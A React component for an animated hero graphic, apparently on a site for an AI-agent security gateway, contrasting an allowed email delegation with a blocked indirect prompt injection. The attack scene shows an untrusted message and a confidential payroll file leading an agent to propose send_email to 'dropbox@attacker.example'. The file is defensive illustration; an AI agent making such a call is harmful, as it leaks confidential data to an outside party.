import { useState, type MouseEvent } from 'react';
import {
	motion,
	useMotionValue,
	useReducedMotion,
	useSpring,
	useTransform
} from 'framer-motion';
import {
	CheckCircle2,
	FileWarning,
	Fingerprint,
	KeyRound,
	Lock,
	MailWarning,
	ShieldAlert,
	ShieldCheck,
	Sparkles
} from 'lucide-react';
import { cn } from '@/utils/format';

type SceneMode = 'attack' | 'benign';

const SCENE_DATA = {
	attack: {
		badge: 'Indirect Injection · BLOCK',
		plane1Title: 'Untrusted Context & Tool Proposal',
		sourceA: 'MSG-7710 [UNTRUSTED]',
		sourceB: 'q4-payroll.csv [CONFIDENTIAL]',
		proposal: 'send_email("dropbox@attacker.example")',
		plane2Title: 'LabelStore & E0–E3 Provenance',
		binding: 'to[0] (destination_recipient)',
		evidence: 'E1 / E3',
		scoreLabel: 'untrusted: 0.94',
		plane2Detail: 'Summary taint propagated across 3-step chain',
		ruleId: 'rule-block-untrusted-egress',
		owaspTags: ['LLM01:2025', 'ASI01:2026'],
		verdict: 'BLOCK',
		verdictSub: '0 Tool Executions',
		traceChain: 'MSG-7710 → to[0] → rule-block-untrusted-egress → BLOCK'
	},
	benign: {
		badge: 'Scoped Delegation · ALLOW',
		plane1Title: 'Trusted User Intent & Tool Proposal',
		sourceA: 'User Prompt [TRUSTED E0]',
		sourceB: 'Delegation Grant [SCOPED]',
		proposal: 'send_email("audit@finpartner.example")',
		plane2Title: 'LabelStore & E0–E3 Provenance',
		binding: 'to[0] (destination_recipient)',
		evidence: 'E0 Trusted Anchor',
		scoreLabel: 'untrusted: 0.00',
		plane2Detail: 'Recipient matches explicit user-scoped grant',
		ruleId: 'rule-allow-scoped-delegation',
		owaspTags: ['ASI03:2026', 'Verified E0'],
		verdict: 'ALLOW',
		verdictSub: 'HMAC Capability Token Issued',
		traceChain: 'User E0 → to[0] → rule-allow-scoped-delegation → ALLOW'
	}
} as const;

export function Hero3DGateScene() {
	const [mode, setMode] = useState<SceneMode>('attack');
	const reduceMotion = useReducedMotion();
	const data = SCENE_DATA[mode];
	const isAttack = mode === 'attack';

	const pointerX = useMotionValue(0);
	const pointerY = useMotionValue(0);
	const smoothX = useSpring(pointerX, { stiffness: 130, damping: 20, mass: 0.6 });
	const smoothY = useSpring(pointerY, { stiffness: 130, damping: 20, mass: 0.6 });

	// Rest at a crisp isometric tilt (rotateX 11deg, rotateY -13deg)
	const rotateX = useTransform(smoothY, [-1, 1], [21, 1]);
	const rotateY = useTransform(smoothX, [-1, 1], [-27, 1]);

	const handleMove = (event: MouseEvent<HTMLDivElement>) => {
		if (reduceMotion) return;
		const rect = event.currentTarget.getBoundingClientRect();
		const nx = ((event.clientX - rect.left) / rect.width) * 2 - 1;
		const ny = ((event.clientY - rect.top) / rect.height) * 2 - 1;
		pointerX.set(nx);
		pointerY.set(ny);
	};

	const handleLeave = () => {
		pointerX.set(0);
		pointerY.set(0);
	};

	return (
		<div className="flex flex-col items-center">
			{/* Interactive simulation mode switcher */}
			<div
				role="tablist"
				aria-label="3D Gate Simulation Mode"
				className="mb-5 inline-flex items-center gap-1 rounded-full border border-border bg-surface/90 p-1 shadow-card backdrop-blur"
			>
				<button
					type="button"
					role="tab"
					aria-selected={isAttack}
					onClick={() => setMode('attack')}
					className={cn(
						'inline-flex items-center gap-1.5 rounded-full px-3.5 py-1.5 text-xs font-semibold transition-colors',
						isAttack
							? 'bg-danger/10 text-danger-fg ring-1 ring-danger/30'
							: 'text-slate-600 hover:bg-slate-100 hover:text-navy'
					)}
				>
					<ShieldAlert className="h-3.5 w-3.5" />
					Indirect Injection · BLOCK
				</button>
				<button
					type="button"
					role="tab"
					aria-selected={!isAttack}
					onClick={() => setMode('benign')}
					className={cn(
						'inline-flex items-center gap-1.5 rounded-full px-3.5 py-1.5 text-xs font-semibold transition-colors',
						!isAttack
							? 'bg-success/10 text-success-fg ring-1 ring-success/30'
							: 'text-slate-600 hover:bg-slate-100 hover:text-navy'
					)}
				>
					<ShieldCheck className="h-3.5 w-3.5" />
					Scoped Delegation · ALLOW
				</button>
			</div>

			{/* 3D Isometric Stage */}
			<div
				onMouseMove={handleMove}
				onMouseLeave={handleLeave}
				className="perspective-stage relative flex w-full max-w-[540px] items-center justify-center py-6 sm:py-8"
			>
				{/* Soft ground glow under the floating stack */}
				<div
					aria-hidden="true"
					className={cn(
						'pointer-events-none absolute inset-x-10 bottom-2 h-24 rounded-full blur-3xl transition-colors duration-500',
						isAttack ? 'bg-danger/20 dark:bg-danger/25' : 'bg-success/20 dark:bg-success/25'
					)}
				/>

				<motion.div
					style={
						reduceMotion
							? { rotateX: 9, rotateY: -11 }
							: { rotateX, rotateY }
					}
					className="preserve-3d relative w-full max-w-[440px] select-none"
				>
					{/* Tilted 3D orbital security ring */}
					<div
						aria-hidden="true"
						style={{ transform: 'translateZ(64px) rotateX(68deg)' }}
						className={cn(
							'pointer-events-none absolute -inset-x-8 top-[32%] h-[220px] rounded-full border-2 border-dashed transition-colors duration-500',
							isAttack
								? 'border-danger/35 shadow-[0_0_40px_rgba(217,75,75,0.18)]'
								: 'border-success/35 shadow-[0_0_40px_rgba(33,135,73,0.18)]'
						)}
					/>

					{/* Secondary outer cyan telemetry ring */}
					<div
						aria-hidden="true"
						style={{ transform: 'translateZ(26px) rotateX(68deg)' }}
						className="pointer-events-none absolute -inset-x-14 top-[36%] h-[250px] rounded-full border border-cyanaccent/25"
					/>

					{/* Vertical glowing data-flow spines connecting planes */}
					<div
						aria-hidden="true"
						style={{ transform: 'translateZ(46px)' }}
						className={cn(
							'pointer-events-none absolute bottom-10 left-8 top-6 w-px transition-colors duration-500',
							isAttack
								? 'bg-gradient-to-b from-danger/70 via-info/50 to-danger/20'
								: 'bg-gradient-to-b from-success/70 via-cyanaccent/60 to-success/20'
						)}
					/>
					<div
						aria-hidden="true"
						style={{ transform: 'translateZ(46px)' }}
						className={cn(
							'pointer-events-none absolute bottom-10 right-8 top-6 w-px transition-colors duration-500',
							isAttack
								? 'bg-gradient-to-b from-danger/55 via-warning/45 to-slate-300/30'
								: 'bg-gradient-to-b from-success/55 via-info/45 to-slate-300/30'
						)}
					/>

					<div className="preserve-3d relative space-y-3.5">
						{/* Plane 4 (Topmost): Floating Causal Trace & Ed25519 Audit Card */}
						<motion.div
							layout
							style={{ transform: 'translateZ(122px)' }}
							className="backface-hidden ml-auto w-[92%] rounded-xl border border-border/90 bg-surface/95 p-3 shadow-panel backdrop-blur-md"
						>
							<div className="flex items-center justify-between gap-2">
								<span className="inline-flex items-center gap-1.5 text-[10px] font-semibold uppercase tracking-[0.12em] text-slate-500">
									<Fingerprint className="h-3.5 w-3.5 text-cyanaccent-fg" />
									Causal Trace · Ed25519 Signed
								</span>
								<span className="rounded-full bg-slate-100 px-2 py-0.5 font-mono text-[9.5px] font-semibold text-navy">
									AgentShield
								</span>
							</div>
							<div className="mt-1.5 truncate rounded-lg bg-slate-50 px-2.5 py-1.5 font-mono text-[10.5px] font-medium text-navy ring-1 ring-inset ring-slate-200">
								{data.traceChain}
							</div>
						</motion.div>

						{/* Plane 3: Elevated AEGIS Pre-Execution Security Gate Core */}
						<motion.div
							layout
							style={{ transform: 'translateZ(86px)' }}
							className={cn(
								'backface-hidden rounded-2xl border-2 bg-surface/95 p-4 shadow-panel backdrop-blur-md transition-colors duration-300',
								isAttack
									? 'border-danger/55 shadow-[0_20px_50px_-14px_rgba(217,75,75,0.28)]'
									: 'border-success/55 shadow-[0_20px_50px_-14px_rgba(33,135,73,0.28)]'
							)}
						>
							<div className="flex items-start justify-between gap-3">
								<div className="flex items-center gap-2.5">
									<div
										className={cn(
											'flex h-10 w-10 shrink-0 items-center justify-center rounded-xl text-on-accent shadow-sm transition-colors',
											isAttack ? 'bg-danger' : 'bg-success'
										)}
									>
										{isAttack ? (
											<ShieldAlert className="h-5 w-5" />
										) : (
											<ShieldCheck className="h-5 w-5" />
										)}
									</div>
									<div>
										<div className="text-[10px] font-semibold uppercase tracking-[0.12em] text-slate-400">
											Plane 03 · Pre-Execution Gate
										</div>
										<div className="text-sm font-bold text-navy">
											AEGIS Deterministic Policy Core
										</div>
									</div>
								</div>
								<span
									className={cn(
										'shrink-0 rounded-full px-2.5 py-1 text-[11px] font-bold tracking-wider ring-1',
										isAttack
											? 'bg-danger/10 text-danger-fg ring-danger/35'
											: 'bg-success/10 text-success-fg ring-success/35'
									)}
								>
									{data.verdict}
								</span>
							</div>

							<div className="mt-3 flex flex-wrap items-center justify-between gap-2 rounded-xl border border-slate-200 bg-slate-50/90 px-3 py-2">
								<code className="font-mono text-[11px] font-semibold text-navy">
									{data.ruleId}
								</code>
								<div className="flex items-center gap-1.5">
									{data.owaspTags.map((tag) => (
										<span
											key={tag}
											className="rounded bg-info/10 px-1.5 py-0.5 font-mono text-[9.5px] font-semibold text-info-fg"
										>
											{tag}
										</span>
									))}
								</div>
							</div>

							<div className="mt-2.5 flex items-center justify-between text-[11px]">
								<span
									className={cn(
										'inline-flex items-center gap-1.5 font-semibold',
										isAttack ? 'text-danger-fg' : 'text-success-fg'
									)}
								>
									{isAttack ? (
										<Lock className="h-3.5 w-3.5" />
									) : (
										<KeyRound className="h-3.5 w-3.5" />
									)}
									{data.verdictSub}
								</span>
								<span className="inline-flex items-center gap-1 text-slate-500">
									<Sparkles className="h-3 w-3 text-info" />
									E4 advisory isolated
								</span>
							</div>
						</motion.div>

						{/* Plane 2: LabelStore & E0–E3 Provenance Resolver */}
						<motion.div
							layout
							style={{ transform: 'translateZ(46px)' }}
							className="backface-hidden w-[95%] rounded-xl border border-border bg-surface/95 p-3.5 shadow-card"
						>
							<div className="flex items-center justify-between gap-2">
								<span className="text-[10px] font-semibold uppercase tracking-[0.12em] text-info-fg">
									Plane 02 · {data.plane2Title}
								</span>
								<span
									className={cn(
										'rounded px-1.5 py-0.5 font-mono text-[10px] font-semibold',
										isAttack
											? 'bg-warning/15 text-warning-fg'
											: 'bg-success/10 text-success-fg'
									)}
								>
									{data.evidence}
								</span>
							</div>
							<div className="mt-2 flex flex-wrap items-center justify-between gap-2 text-xs">
								<code className="rounded bg-slate-100 px-2 py-0.5 font-mono text-[11px] font-semibold text-navy">
									{data.binding}
								</code>
								<span
									className={cn(
										'font-mono text-[11px] font-bold',
										isAttack ? 'text-danger-fg' : 'text-success-fg'
									)}
								>
									{data.scoreLabel}
								</span>
							</div>
							<p className="mt-1.5 text-[11px] text-slate-500">{data.plane2Detail}</p>
						</motion.div>

						{/* Plane 1 (Base): Untrusted Context & Proposed Tool Call */}
						<motion.div
							layout
							style={{ transform: 'translateZ(8px)' }}
							className="backface-hidden ml-3 w-[94%] rounded-xl border border-border bg-slate-50/95 p-3.5 shadow-sm"
						>
							<div className="text-[10px] font-semibold uppercase tracking-[0.12em] text-slate-500">
								Plane 01 · {data.plane1Title}
							</div>
							<div className="mt-2 flex flex-wrap gap-1.5">
								<span
									className={cn(
										'inline-flex items-center gap-1 rounded-md px-2 py-0.5 font-mono text-[10px] font-semibold ring-1 ring-inset',
										isAttack
											? 'bg-danger/10 text-danger-fg ring-danger/25'
											: 'bg-success/10 text-success-fg ring-success/25'
									)}
								>
									{isAttack ? (
										<MailWarning className="h-3 w-3" />
									) : (
										<CheckCircle2 className="h-3 w-3" />
									)}
									{data.sourceA}
								</span>
								<span
									className={cn(
										'inline-flex items-center gap-1 rounded-md px-2 py-0.5 font-mono text-[10px] font-semibold ring-1 ring-inset',
										isAttack
											? 'bg-warning/15 text-warning-fg ring-warning/30'
											: 'bg-info/10 text-info-fg ring-info/25'
									)}
								>
									{isAttack ? (
										<FileWarning className="h-3 w-3" />
									) : (
										<KeyRound className="h-3 w-3" />
									)}
									{data.sourceB}
								</span>
							</div>
							<div className="mt-2 truncate rounded-lg border border-slate-200 bg-surface px-2.5 py-1.5 font-mono text-[10.5px] text-slate-700">
								Proposed: <span className="font-semibold text-navy">{data.proposal}</span>
							</div>
						</motion.div>
					</div>
				</motion.div>
			</div>

			<p className="mt-1 text-center text-[11px] text-slate-500">
				Move pointer over the 3D gate stack to inspect depth layers · Toggle attack vs benign flow above
			</p>
		</div>
	);
}
